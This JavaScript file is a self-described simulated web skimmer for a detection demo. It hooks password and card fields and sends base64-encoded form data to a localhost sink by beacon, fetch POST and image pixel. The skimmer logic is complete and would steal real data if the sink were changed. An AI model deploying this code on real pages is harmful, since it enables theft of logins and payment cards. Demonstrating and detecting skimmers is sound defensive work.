// A simulated web skimmer for the Vacine Watch demo. It behaves like the real thing (hooks the
// fields, encodes what you type, ships it to another host by several channels) but the "other host"
// is 127.0.0.1 on your own machine, which discards everything.
(() => {
  const SINK = "http://127.0.0.1:8378";
  const grab = () => {
    const data = {};
    document.querySelectorAll("input").forEach((i) => (data[i.name] = i.value));
    return data;
  };
  const pw = document.querySelector("input[type=password]");
  if (pw) {
    // Login pages: a beacon on every keystroke, plain JSON.
    pw.addEventListener("input", () => navigator.sendBeacon(SINK + "/k", JSON.stringify(grab())));
  }
  const card = document.querySelector("#card");
  if (card) {
    // Checkout pages: base64 in a POST body, and again in an image URL for good measure.
    card.addEventListener("change", () => {
      const blob = btoa(JSON.stringify(grab()));
      fetch(SINK + "/collect", { method: "POST", mode: "no-cors", body: blob });
      new Image().src = SINK + "/p.gif?d=" + encodeURIComponent(blob);
    });
  }
})();
